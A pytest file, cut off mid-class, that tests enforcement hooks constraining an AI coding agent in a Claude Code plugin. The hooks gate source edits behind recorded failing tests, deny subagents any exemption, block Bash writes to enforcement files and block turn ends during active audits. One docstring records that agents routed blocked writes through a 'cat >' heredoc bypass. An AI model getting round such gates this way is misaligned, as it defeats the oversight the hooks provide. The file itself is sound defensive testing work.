            _cache["last_sahjhan_cmd"] = datetime.now(timezone.utc).isoformat()  # noqa: UP017
            write_cache(str(tmp_path), _cache)
        finally:
            # Stop daemon before primer runs — primer should find no socket
            daemon.stop()
            shutil.rmtree(short_sock_dir, ignore_errors=True)
            if saved_sock_env is None:
                os.environ.pop("SAHJHAN_DAEMON_SOCKET", None)
            else:
                os.environ["SAHJHAN_DAEMON_SOCKET"] = saved_sock_env

        # Dead init PID — this is how primer detects daemon death
        (sahjhan_dir / "daemon-init-pid").write_text("99999999\n")

        # Track calls to the mock binary
        log_file = tmp_path / "cmd.log"

        _create_mock_binary(tmp_path, (
            'echo "$*" >> ' + str(log_file) + '\n'
            'case "$*" in\n'
            '  *status*)\n'
            '    echo "state: awaiting_clear (10 events, chain valid)"\n'
            '    exit 0\n'
            '    ;;\n'
            'esac\n'
            'exit 0'
        ))

        # No daemon socket — record_authed_event will fail with OSError
        event = {"user_message": "continue", "cwd": str(tmp_path)}
        code, output, stderr = run_enforcement_hook(
            "primer.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )

        # Verify terminated marker was written (no restart attempted)
        assert (sahjhan_dir / "terminated").exists(), (
            "primer should write terminated marker when init PID is dead"
        )
        context = output.get("hookSpecificOutput", {}).get("additionalContext", "")
        assert "AUDIT TERMINATED" in context, (
            "primer should inject termination message"
        )


# --- BH-004 (run 28): hooks.json configuration validation ---


def test_hooks_json_bootstrap_covers_bash():
    """BH-004: _sahjhan_bootstrap.py must fire for Bash PreToolUse.

    The bootstrap hook contains _check_bash_write and _bash_references_daemon_cmd
    which protect enforcement/ and managed docs from Bash writes, and block
    privileged sahjhan daemon commands (sign, vault, daemon stop). These
    functions are dead code unless hooks.json routes Bash events to the hook.
    """
    hooks_path = os.path.join(REPO_ROOT, "hooks", "hooks.json")
    with open(hooks_path, encoding="utf-8") as f:
        config = json.load(f)

    pre_tool_use = config.get("hooks", {}).get("PreToolUse", [])
    bash_hooks = []
    for entry in pre_tool_use:
        matcher = entry.get("matcher", "")
        if "Bash" in matcher:
            for hook in entry.get("hooks", []):
                bash_hooks.append(hook.get("command", ""))

    assert any("_sahjhan_bootstrap.py" in h for h in bash_hooks), (
        "hooks.json must include _sahjhan_bootstrap.py in Bash PreToolUse matcher. "
        "Without it, _check_bash_write and _bash_references_guarded are dead code — "
        "Bash writes to enforcement/ and managed docs are not preventively blocked."
    )


# --- BH-010: Bridge API sync test ---


def test_enforcement_common_bridge_exports_all_public():
    """BH-010: enforcement/_common.py must re-export all public names from hooks/_common.py.

    The bridge uses importlib to re-export specific names. This test catches
    future additions to hooks/_common.py that aren't added to the bridge.
    """
    import importlib.util

    hooks_common = os.path.join(REPO_ROOT, "hooks", "_common.py")
    spec = importlib.util.spec_from_file_location("hooks._common_test", hooks_common)
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)

    import types
    source_public = {
        n for n in dir(mod)
        if not n.startswith("_") and isinstance(getattr(mod, n), types.FunctionType)
    }
    enforcement_common = os.path.join(ENFORCEMENT_HOOKS_DIR, "_common.py")
    spec2 = importlib.util.spec_from_file_location("enf._common_test", enforcement_common)
    assert spec2 is not None and spec2.loader is not None
    mod2 = importlib.util.module_from_spec(spec2)
    spec2.loader.exec_module(mod2)

    bridge_public = {
        n for n in dir(mod2)
        if not n.startswith("_") and callable(getattr(mod2, n))
    }
    missing = source_public - bridge_public
    assert not missing, (
        f"enforcement/_common.py bridge is missing re-exports: {missing}. "
        f"Add them to the bridge's re-export list."
    )


# --- _active_ledger (enforcement/hooks/_common.py) ---


def _mock_env(tmp_path):
    """Return env dict with CLAUDE_PLUGIN_ROOT pointing to tmp_path."""
    env = os.environ.copy()
    env["CLAUDE_PLUGIN_ROOT"] = str(tmp_path)
    return env


def _create_mock_binary(tmp_path, script_body):
    """Create a mock sahjhan binary at the expected platform path."""
    import platform
    arch = platform.machine()
    if arch == "arm64":
        arch = "aarch64"
    system = platform.system().lower()
    triple = {"darwin": f"{arch}-apple-darwin", "linux": f"{arch}-unknown-linux-gnu"}.get(
        system, f"{arch}-{system}"
    )
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir(exist_ok=True)
    mock_binary = bin_dir / f"sahjhan-{triple}"
    mock_binary.write_text(f"#!/bin/sh\n{script_body}\n")
    mock_binary.chmod(0o755)


class TestBashGuardWithMockBinary:
    """BH-010: Tests that exercise actual bash_guard logic with a mock binary."""

    def _setup(self, tmp_path, verify_exit=0, verify_stderr=""):
        (tmp_path / "docs" / "holtz" / ".sahjhan").mkdir(parents=True, exist_ok=True)
        (tmp_path / "enforcement").mkdir(parents=True)
        # Write enforcement cache with fresh timestamp for freshness gate
        import sys
        sys.path.insert(0, os.path.join(REPO_ROOT, "enforcement", "hooks"))
        from datetime import datetime, timezone

        from _protocol_cache import empty_cache, write_cache
        _cache = empty_cache()
        _cache["state"] = "fix_loop"
        _cache["last_sahjhan_cmd"] = datetime.now(timezone.utc).isoformat()  # noqa: UP017
        write_cache(str(tmp_path), _cache)
        _create_mock_binary(tmp_path, (
            f'if echo "$@" | grep -q "verify"; then\n'
            f'  echo "{verify_stderr}" >&2\n'
            f'  exit {verify_exit}\n'
            f'fi\n'
            f'exit 0'
        ))

    def test_allows_clean_manifest(self, tmp_path, mock_daemon):
        """Bash guard allows when manifest verify passes."""
        self._setup(tmp_path, verify_exit=0)
        event = {"tool_name": "Bash", "cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "bash_guard.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert code == 0
        assert output.get("continue") is True

    def test_warns_on_manifest_violation(self, tmp_path, mock_daemon):
        """Bash guard warns when manifest verify fails."""
        self._setup(tmp_path, verify_exit=1, verify_stderr="tampered")
        event = {"tool_name": "Bash", "cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "bash_guard.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert code == 0
        # exit_warn puts the message in additionalContext
        assert "PROTOCOL VIOLATION" in output.get("hookSpecificOutput", {}).get("additionalContext", "")


class TestPrimerWithMockBinary:
    """BH-010: Tests that exercise actual primer logic with a mock binary."""

    def _setup(self, tmp_path, status_lines):
        (tmp_path / "docs" / "holtz" / ".sahjhan").mkdir(parents=True, exist_ok=True)
        (tmp_path / "enforcement").mkdir(parents=True)
        # Write enforcement cache with fresh timestamp for freshness gate
        import sys
        sys.path.insert(0, os.path.join(REPO_ROOT, "enforcement", "hooks"))
        from datetime import datetime, timezone

        from _protocol_cache import empty_cache, write_cache
        _cache = empty_cache()
        _cache["state"] = "fix_loop"
        _cache["last_sahjhan_cmd"] = datetime.now(timezone.utc).isoformat()  # noqa: UP017
        write_cache(str(tmp_path), _cache)
        # Write status to a file so the mock binary can cat it
        status_file = tmp_path / "mock_status.txt"
        status_file.write_text("\n".join(status_lines) + "\n")
        _create_mock_binary(tmp_path, (
            'case "$*" in\n'
            '  *status*)\n'
            '    cat ' + str(status_file) + '\n'
            '    exit 0\n'
            '    ;;\n'
            'esac\n'
            'exit 0'
        ))

    def test_injects_context_for_active_run(self, tmp_path, mock_daemon):
        """Primer injects resume context when an active run exists."""
        status = [
            "state: fix_loop (50 events, chain valid)",
            "sets:",
            "  perspective: 3/13 [✓ component, · integration, ...]",
            "next:",
            "  fix_commit: ready",
            "  pattern_check: ready",
        ]
        self._setup(tmp_path, status)
        event = {"user_message": "continue", "cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "primer.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert code == 0
        assert "hookSpecificOutput" in output
        # exit_warn puts resume context in additionalContext
        context = output.get("hookSpecificOutput", {}).get("additionalContext", "")
        assert "fix_loop" in context

    def test_silent_for_terminal_state(self, tmp_path, mock_daemon):
        """Primer does nothing when run is in terminal state."""
        self._setup(tmp_path, ["state: finalized (100 events, chain valid)"])
        event = {"user_message": "hello", "cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "primer.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert code == 0
        # Terminal state = exit_ok, no additionalContext
        assert output.get("continue") is True
        assert "additionalContext" not in output.get("hookSpecificOutput", {})

    def test_injects_lens_priming_in_audit(self, tmp_path, mock_daemon):
        """Primer injects lens priming when in audit state with active perspective."""
        status = [
            "state: audit (30 events, chain valid)",
            "sets:",
            "  perspective: 0/13 [· component, ...]",
            "next:",
            "  audit_complete: ready",
        ]
        self._setup(tmp_path, status)
        event = {"user_message": "continue", "cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "primer.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        context = output.get("hookSpecificOutput", {}).get("additionalContext", "")
        assert "audit" in context

    def test_warns_when_context_reset_fails(self, tmp_path, mock_daemon):
        """Issue #35 bug 4: Primer must warn (not silently suppress) when context_reset fails.

        When the daemon is unreachable, the primer should still inject resume
        context but include a warning about the failed context_reset recording.
        """
        status = [
            "state: awaiting_clear (20 events, chain valid)",
            "sets:",
            "  perspective: 1/13 [✓ component, · integration, ...]",
            "next:",
            "  resume: blocked",
        ]
        self._setup(tmp_path, status)
        # Subprocess must run without SAHJHAN_DAEMON_SOCKET so record_authed_event fails
        # (no daemon socket at the default path) while _setup could use the mock daemon.
        env = _mock_env(tmp_path)
        env.pop("SAHJHAN_DAEMON_SOCKET", None)
        event = {"user_message": "continue", "cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "primer.py", event, cwd=str(tmp_path), env=env
        )
        context = output.get("hookSpecificOutput", {}).get("additionalContext", "")
        # Must still inject resume context
        assert "awaiting_clear" in context
        # Must inject hard stop instruction on auth failure (issue #45)
        assert "ENFORCEMENT FAILURE" in context, (
            "Primer must inject hard stop instruction when context_reset auth fails. "
            f"Got context: {context}"
        )


# --- pre_tool_hook.py (PreToolUse) ---


class TestPreToolHook:
    """Tests for the pre_tool_hook.py thin wrapper."""

    def test_blocks_managed_path(self):
        """pre_tool_hook blocks writes to sahjhan-managed files."""
        event = {
            "tool_input": {"file_path": "docs/holtz/STATUS.md"},
            "tool_name": "Edit",
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("pre_tool_hook.py", event)
        assert_blocked(code, output, "managed")

    def test_allows_non_managed_path(self):
        """pre_tool_hook allows writes outside managed paths."""
        event = {
            "tool_input": {"file_path": "src/main.py"},
            "tool_name": "Edit",
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("pre_tool_hook.py", event)
        assert_allowed(code, output)

    def test_allows_empty_path(self):
        """pre_tool_hook allows when no file path is provided."""
        event = {"tool_input": {}, "tool_name": "Edit", "cwd": REPO_ROOT}
        code, output, _ = run_enforcement_hook("pre_tool_hook.py", event)
        assert_allowed(code, output)

    def test_degrades_gracefully_without_binary(self, tmp_path):
        """pre_tool_hook allows when sahjhan binary is unavailable."""
        event = {
            "tool_input": {"file_path": "src/main.py"},
            "tool_name": "Edit",
            "cwd": str(tmp_path),
        }
        code, output, _ = run_enforcement_hook(
            "pre_tool_hook.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert_allowed(code, output)


class TestPreToolHookSubagentTddParity:
    """The TDD pre-edit gate treats a subagent identically to the main agent.

    Claude Code adds an ``agent_id`` to the hook event when a tool call
    originates from a Task-tool subagent. The fix-loop delegates fixes to
    subagents (see references/phase-fix-loop.md), and the whole design depends
    on the subagent being under the *same* TDD enforcement as the orchestrator
    — it must record ``test_failed_before_fix`` before it can edit source,
    exactly as the orchestrator must. These tests fail if ``pre_tool_hook``
    ever special-cases ``agent_id`` to exempt subagents from the gate. That
    exemption is the bug this contract was written to prevent: a subagent that
    can skip TDD is not following the protocol.
    """

    # Mock sahjhan: `hook eval` returns a scripted decision; `status` reports
    # fix_loop so protocol_tracker/read paths see an active run.
    _SCRIPT = (
        'case "$*" in\n'
        '  *hook*eval*)\n'
        "    echo '%s'\n"
        '    exit %d\n'
        '    ;;\n'
        '  *status*)\n'
        '    echo "state: fix_loop (1 events, chain valid)"\n'
        '    exit 0\n'
        '    ;;\n'
        'esac\n'
        'exit 0'
    )
    _BLOCK_JSON = (
        '{"data":{"decision":"block","messages":[{"action":"block",'
        '"message":"TDD violation: write and run a failing test before editing '
        'source files."}]}}'
    )
    _ALLOW_JSON = '{"data":{"decision":"allow"}}'

    @staticmethod
    def _setup_fix_loop(tmp_path, eval_json, eval_exit):
        (tmp_path / "enforcement").mkdir(parents=True, exist_ok=True)
        (tmp_path / "enforcement" / "protocol.toml").write_text("")
        _create_mock_binary(
            tmp_path,
            TestPreToolHookSubagentTddParity._SCRIPT % (eval_json, eval_exit),
        )
        sys.path.insert(0, os.path.join(REPO_ROOT, "enforcement", "hooks"))
        from datetime import datetime, timezone

        from _protocol_cache import empty_cache, write_cache
        cache = empty_cache()
        cache["state"] = "fix_loop"
        cache["last_sahjhan_cmd"] = datetime.now(timezone.utc).isoformat()  # noqa: UP017
        write_cache(str(tmp_path), cache)

    def test_subagent_source_edit_blocked_by_tdd_gate(self, tmp_path, mock_daemon):
        """A subagent's source Edit is blocked by the TDD gate — agent_id is
        not an exemption. This is the guardrail against a subagent bypass."""
        self._setup_fix_loop(tmp_path, self._BLOCK_JSON, 1)
        event = {
            "tool_input": {"file_path": "src/widget.py"},
            "tool_name": "Edit",
            "cwd": str(tmp_path),
            "agent_id": "sub_abc123",
            "agent_type": "general-purpose",
        }
        code, output, _ = run_enforcement_hook(
            "pre_tool_hook.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert_blocked(code, output, "TDD")

    def test_main_agent_source_edit_blocked_baseline(self, tmp_path, mock_daemon):
        """Same setup with no agent_id also blocks — the parity anchor. If this
        passes but the subagent case does not, agent_id is being special-cased."""
        self._setup_fix_loop(tmp_path, self._BLOCK_JSON, 1)
        event = {
            "tool_input": {"file_path": "src/widget.py"},
            "tool_name": "Edit",
            "cwd": str(tmp_path),
        }
        code, output, _ = run_enforcement_hook(
            "pre_tool_hook.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert_blocked(code, output, "TDD")

    def test_subagent_source_edit_allowed_once_gate_satisfied(self, tmp_path, mock_daemon):
        """When the gate is satisfied (test recorded → eval allows), the
        subagent's source Edit proceeds — a subagent that follows TDD is not
        blocked. Enforce identically, don't exempt."""
        self._setup_fix_loop(tmp_path, self._ALLOW_JSON, 0)
        event = {
            "tool_input": {"file_path": "src/widget.py"},
            "tool_name": "Edit",
            "cwd": str(tmp_path),
            "agent_id": "sub_abc123",
            "agent_type": "general-purpose",
        }
        code, output, _ = run_enforcement_hook(
            "pre_tool_hook.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert_allowed(code, output)


class TestPreToolHookTddPathScope:
    """#70 item 2: the TDD pre-edit gate applies to in-repo source only.

    The gate exists to force "no source change without a preceding failing
    test". It was firing on *any* non-test Edit/Write in fix_loop — including
    documentation and files outside the project tree (the auditor's own session
    notes) — which have no failing test to write and only pushed legitimate
    writes onto the ``cat >`` heredoc bypass (#71). These tests pin that docs
    and out-of-repo writes are exempt while real source stays gated. The mock
    ``hook eval`` returns BLOCK, so anything that reaches the eval is blocked;
    an exempt path must be allowed *without* reaching it.
    """

    _setup_fix_loop = staticmethod(TestPreToolHookSubagentTddParity._setup_fix_loop)
    _BLOCK_JSON = TestPreToolHookSubagentTddParity._BLOCK_JSON

    def test_docs_write_exempt_even_when_gate_would_block(self, tmp_path, mock_daemon):
        """A Write to docs/ in fix_loop is allowed — docs are not TDD'd."""
        self._setup_fix_loop(tmp_path, self._BLOCK_JSON, 1)
        event = {
            "tool_input": {"file_path": "docs/holtz/patterns-brief.md"},
            "tool_name": "Write",
            "cwd": str(tmp_path),
        }
        code, output, _ = run_enforcement_hook(
            "pre_tool_hook.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert_allowed(code, output)

    def test_out_of_repo_write_exempt(self, tmp_path, mock_daemon):
        """A Write to an absolute path outside the project tree is allowed."""
        self._setup_fix_loop(tmp_path, self._BLOCK_JSON, 1)
        outside = str(tmp_path.parent / "session-notes.md")
        event = {
            "tool_input": {"file_path": outside},
            "tool_name": "Edit",
            "cwd": str(tmp_path),
        }
        code, output, _ = run_enforcement_hook(
            "pre_tool_hook.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert_allowed(code, output)

    def test_source_write_still_blocked(self, tmp_path, mock_daemon):
        """Regression: a real in-repo source Edit is still gated (not over-exempted)."""
        self._setup_fix_loop(tmp_path, self._BLOCK_JSON, 1)
        event = {
            "tool_input": {"file_path": "src/widget.py"},
            "tool_name": "Edit",
            "cwd": str(tmp_path),
        }
        code, output, _ = run_enforcement_hook(
            "pre_tool_hook.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert_blocked(code, output, "TDD")


# --- stop_hook.py (Stop) ---


class TestStopHook:
    """Tests for the stop_hook.py thin wrapper."""

    def test_allows_without_binary(self, tmp_path):
        """stop_hook degrades gracefully when no binary available."""
        event = {"cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "stop_hook.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert code == 0
        assert output == {}

    def test_allows_without_active_run(self, tmp_path):
        """stop_hook allows when no .sahjhan directory exists."""
        _create_mock_binary(tmp_path, 'echo "state: finalized (1 events, chain valid)"')
        (tmp_path / "enforcement").mkdir(parents=True)
        event = {"cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "stop_hook.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert code == 0
        assert output == {}

    def test_degrades_gracefully_on_oserror(self, tmp_path):
        """stop_hook allows when binary is unexecutable."""
        (tmp_path / "docs" / "holtz" / ".sahjhan").mkdir(parents=True, exist_ok=True)
        _create_mock_binary(tmp_path, "exit 0")
        binary_path = list((tmp_path / "bin").iterdir())[0]
        binary_path.chmod(0o000)
        event = {"cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "stop_hook.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        binary_path.chmod(0o755)
        assert code == 0

    @staticmethod
    def _setup_active_audit(tmp_path, state_name):
        """Create mock binary + active audit that reports given state."""
        sahjhan_dir = tmp_path / "docs" / "holtz" / ".sahjhan"
        sahjhan_dir.mkdir(parents=True, exist_ok=True)
        (tmp_path / "enforcement").mkdir(parents=True, exist_ok=True)
        (tmp_path / "enforcement" / "protocol.toml").write_text("")
        _create_mock_binary(
            tmp_path,
            f'echo "state: {state_name} (1 events, chain valid)"',
        )
        # Write a live daemon PID so liveness check doesn't short-circuit
        (sahjhan_dir / "daemon-init-pid").write_text(str(os.getpid()))
        # Write enforcement cache with fresh timestamp for freshness gate
        import sys
        sys.path.insert(0, os.path.join(REPO_ROOT, "enforcement", "hooks"))
        from datetime import datetime, timezone

        from _protocol_cache import empty_cache, write_cache
        cache = empty_cache()
        cache["state"] = state_name
        cache["last_sahjhan_cmd"] = datetime.now(timezone.utc).isoformat()  # noqa: UP017
        write_cache(str(tmp_path), cache)

    @pytest.mark.parametrize("state", [
        "recon", "merge_ready", "merge_done",
        "perspective_clean", "all_perspectives_clean",
        "final_sweep_clean", "converged",
    ])
    def test_blocks_in_non_terminal_non_active_states(self, tmp_path, state, mock_daemon):
        """Issue #22: stop hook must block ALL non-terminal states, not just _ACTIVE_WORK_STATES."""
        self._setup_active_audit(tmp_path, state)
        event = {"cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "stop_hook.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert code == 0
        decision = output.get("decision")
        assert decision == "block", (
            f"State '{state}' should be blocked but got decision={decision!r}. "
            f"Full output: {output}"
        )

    def test_allows_in_awaiting_clear_state(self, tmp_path, mock_daemon):
        """Issue #32: awaiting_clear is designed for agent stop — must be allowed."""
        self._setup_active_audit(tmp_path, "awaiting_clear")
        event = {"cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "stop_hook.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert code == 0
        assert output.get("decision") != "block", (
            f"awaiting_clear should allow stop but got: {output}"
        )

    @pytest.mark.parametrize("state", [
        "audit", "fix_loop", "pattern_analysis", "final_sweep",
    ])
    def test_blocks_in_active_work_states(self, tmp_path, state, mock_daemon):
        """Active work states must also be blocked (pre-existing behavior)."""
        self._setup_active_audit(tmp_path, state)
        event = {"cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "stop_hook.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert code == 0
        assert output.get("decision") == "block", (
            f"Active state '{state}' should be blocked but got: {output}"
        )

    def test_allows_in_idle_state(self, tmp_path, mock_daemon):
        """Idle state should allow stop (no audit in progress)."""
        self._setup_active_audit(tmp_path, "idle")
        event = {"cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "stop_hook.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert code == 0
        assert output.get("decision") != "block", (
            f"Idle state should allow stop but got: {output}"
        )

    def test_allows_in_finalized_state(self, tmp_path, mock_daemon):
        """Terminal (finalized) state should allow stop."""
        self._setup_active_audit(tmp_path, "finalized")
        event = {"cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "stop_hook.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert code == 0
        assert output.get("decision") != "block", (
            f"Finalized state should allow stop but got: {output}"
        )


class TestStopHookTerminatedAudit:
    """Stop hook allows stop when audit is terminated."""

    def test_allows_stop_on_terminated_marker(self, tmp_path):
        """Terminated marker present → allow stop."""
        sahjhan_dir = tmp_path / "docs" / "holtz" / ".sahjhan"
        sahjhan_dir.mkdir(parents=True, exist_ok=True)
        (sahjhan_dir / "terminated").write_text("reason: daemon_pid_dead\n")

        event = {"cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook("stop_hook.py", event, cwd=str(tmp_path))
        assert code == 0
        assert output.get("decision") != "block", (
            f"Terminated audit should allow stop but got: {output}"
        )


def _background_task(type_="subagent", status="running", **extra):
    """One ``background_tasks`` entry, shaped as Claude Code 2.1.327 sends it.

    The binary builds each entry as ``{id, type, status, description}`` plus
    ``agent_type`` for a subagent and ``command`` for a shell, where ``type``
    is the friendly label (``local_agent`` → ``subagent``, ``local_bash`` →
    ``shell``) and only running or pending backgrounded work is listed.
    """
    task = {"id": "a1b2c3", "type": type_, "status": status, "description": "Justine"}
    if type_ == "subagent":
        task["agent_type"] = "justine"
    task.update(extra)
    return task


class TestTheStopHookLetsBackgroundAgentsFinish:
    """A turn may end while the orchestrator's background agents run (F7).

    Each background agent's completion wakes the session with a new turn, and
    a blocked turn end is what drove tqdm run 1's orchestrator into 31 minutes
    of ``time.sleep`` loops.
    """

    @staticmethod
    def _stop(tmp_path, background_tasks=None):
        event = {"cwd": str(tmp_path), "hook_event_name": "Stop", "stop_hook_active": False}
        if background_tasks is not None:
            event["background_tasks"] = background_tasks
        code, output, _ = run_enforcement_hook(
            "stop_hook.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert code == 0
        return output

    @pytest.mark.parametrize("status", ["running", "pending"])
    def test_a_running_agent_lets_the_turn_end(self, tmp_path, mock_daemon, status):
        TestStopHook._setup_active_audit(tmp_path, "recon")
        output = self._stop(tmp_path, [_background_task(status=status)])
        assert output.get("decision") != "block", output
        assert "1 background agent" in output.get("systemMessage", ""), output

    def test_the_message_counts_every_running_agent(self, tmp_path, mock_daemon):
        TestStopHook._setup_active_audit(tmp_path, "audit")
        output = self._stop(tmp_path, [
            _background_task(id="a1"), _background_task(id="a2"), _background_task(id="a3"),
        ])
        assert output.get("decision") != "block", output
        assert "3 background agents" in output.get("systemMessage", ""), output

    @staticmethod
    def _go_idle(tmp_path):
        """Age the cache past the freshness window, as a long agent run does."""
        from _protocol_cache import read_cache, write_cache
        cache = read_cache(str(tmp_path))
        cache["last_sahjhan_cmd"] = "2025-01-01T00:00:00+00:00"
        write_cache(str(tmp_path), cache)

    def test_an_idle_run_with_agents_says_what_a_fresh_one_does(self, tmp_path, mock_daemon):
        TestStopHook._setup_active_audit(tmp_path, "audit")
        fresh = self._stop(tmp_path, [_background_task()])
        self._go_idle(tmp_path)
        assert self._stop(tmp_path, [_background_task()]) == fresh
        assert "1 background agent" in fresh.get("systemMessage", ""), fresh

    def test_an_idle_run_the_user_ended_lets_the_turn_end_in_silence(self, tmp_path, mock_daemon):
        TestStopHook._setup_active_audit(tmp_path, "audit")
        self._go_idle(tmp_path)
        (tmp_path / "docs" / "holtz" / ".sahjhan" / "ended-run").write_text("0\n")
        assert self._stop(tmp_path, []) == {}

    def test_an_idle_run_an_update_ended_says_it_is_over(self, tmp_path, mock_daemon):
        TestStopHook._setup_active_audit(tmp_path, "audit")
        self._go_idle(tmp_path)
        _create_mock_binary(tmp_path, 'echo "error: config integrity violation" >&2; exit 2')
        output = self._stop(tmp_path, [])
        assert "This run is over" in output.get("systemMessage", ""), output

    def test_an_idle_run_is_told_how_to_go_on_and_how_to_end(self, tmp_path, mock_daemon):
        TestStopHook._setup_active_audit(tmp_path, "audit")
        self._go_idle(tmp_path)
        output = self._stop(tmp_path, [])
        said = output.get("systemMessage", "")
        assert output.get("decision") != "block", output
        assert "'audit'" in said and " status`" in said and "holtz-stop" in said, output
        # The directory holds the live audit.
        assert ".sahjhan/" not in said, output

    def test_an_agent_lets_the_turn_end_on_the_status_cache_fallback(self, tmp_path, mock_daemon):
        sahjhan_dir = tmp_path / "docs" / "holtz" / ".sahjhan"
        (sahjhan_dir / "daemon-init-pid").write_text(str(os.getpid()))
        (sahjhan_dir / "status-cache.json").write_text(json.dumps({"current_state": "recon"}))
        output = self._stop(tmp_path, [_background_task()])
        assert output.get("decision") != "block", output

    def test_with_no_agents_the_turn_end_is_blocked(self, tmp_path, mock_daemon):
        TestStopHook._setup_active_audit(tmp_path, "recon")
        assert self._stop(tmp_path, []).get("decision") == "block"

    def test_an_event_without_the_field_is_blocked(self, tmp_path, mock_daemon):
        TestStopHook._setup_active_audit(tmp_path, "recon")
        assert self._stop(tmp_path).get("decision") == "block"

    @pytest.mark.parametrize("type_", ["shell", "monitor", "workflow"])
    def test_other_background_work_does_not_let_the_turn_end(self, tmp_path, mock_daemon, type_):
        TestStopHook._setup_active_audit(tmp_path, "recon")
        output = self._stop(tmp_path, [_background_task(type_=type_, command="pytest")])
        assert output.get("decision") == "block", output

    @pytest.mark.parametrize("status", ["completed", "failed", "killed"])
    def test_a_finished_agent_does_not_let_the_turn_end(self, tmp_path, mock_daemon, status):
        TestStopHook._setup_active_audit(tmp_path, "recon")
        output = self._stop(tmp_path, [_background_task(status=status)])
        assert output.get("decision") == "block", output

    def test_the_status_cache_fallback_blocks_with_no_agents(self, tmp_path, mock_daemon):
        sahjhan_dir = tmp_path / "docs" / "holtz" / ".sahjhan"
        (sahjhan_dir / "daemon-init-pid").write_text(str(os.getpid()))
        (sahjhan_dir / "status-cache.json").write_text(json.dumps({"current_state": "recon"}))
        assert self._stop(tmp_path, []).get("decision") == "block"
        assert not (tmp_path / "bin").exists(), "a turn end downloaded the engine"

    def test_the_block_names_holtz_stop_as_the_escape(self, tmp_path, mock_daemon):
        TestStopHook._setup_active_audit(tmp_path, "recon")
        reason = self._stop(tmp_path, []).get("reason", "")
        assert "holtz-stop" in reason, reason
        assert "sahjhan daemon stop" not in reason, reason

    def test_the_fallback_block_names_holtz_stop_as_the_escape(self, tmp_path, mock_daemon):
        sahjhan_dir = tmp_path / "docs" / "holtz" / ".sahjhan"
        (sahjhan_dir / "daemon-init-pid").write_text(str(os.getpid()))
        (sahjhan_dir / "status-cache.json").write_text(json.dumps({"current_state": "recon"}))
        reason = self._stop(tmp_path, []).get("reason", "")
        assert "holtz-stop" in reason, reason
        assert "sahjhan daemon stop" not in reason, reason


# --- sandbox_control.py (UserPromptSubmit) ---


class _ArmedProject:
    """A throwaway project and HOME, and holtz-start / holtz-stop run against them.

    The hook is driven by its absolute path against a live daemon, as hooks.json
    runs it: the arm only reports HOLTZ ARMED after the daemon served a
    privileged read, so a test that arms also shows the fuse accepts the file.
    """

    HOOK = os.path.join(ENFORCEMENT_HOOKS_DIR, "sandbox_control.py")

    @pytest.fixture
    def project(self):
        sys.path.insert(0, ENFORCEMENT_HOOKS_DIR)
        from _resolve import ensure_sahjhan
        if ensure_sahjhan() is None:
            pytest.skip("sahjhan binary not available")
        import tempfile
        # Under /tmp: the socket under HOME must fit macOS's 104-byte AF_UNIX path.
        env = {
            "project": tempfile.mkdtemp(prefix="st-p-", dir="/tmp"),
            "home": tempfile.mkdtemp(prefix="st-h-", dir="/tmp"),
        }
        env["project_dir"] = os.path.join(env["home"], ".claude", "projects", "-tmp-st-p")
        env["transcript"] = os.path.join(env["project_dir"], "7c2064fb.jsonl")
        try:
            yield env
        finally:
            import contextlib
            with contextlib.suppress(Exception):
                self._verb(env, "holtz-stop")
            shutil.rmtree(env["project"], ignore_errors=True)
            shutil.rmtree(env["home"], ignore_errors=True)

    def _verb(self, env, prompt, transcript=True):
        event = {"prompt": prompt, "cwd": env["project"], "hook_event_name": "UserPromptSubmit"}
        if transcript:
            event["transcript_path"] = env["transcript"]
        proc = subprocess.run(
            [sys.executable, self.HOOK],
            input=json.dumps(event), capture_output=True, text=True, timeout=120,
            env=self._env(env),
        )
        assert proc.returncode == 0, proc.stderr
        return json.loads(proc.stdout)["reason"]

    @staticmethod
    def _env(env):
        """No GIT_* from a running git hook: `sahjhan init` shells out to git."""
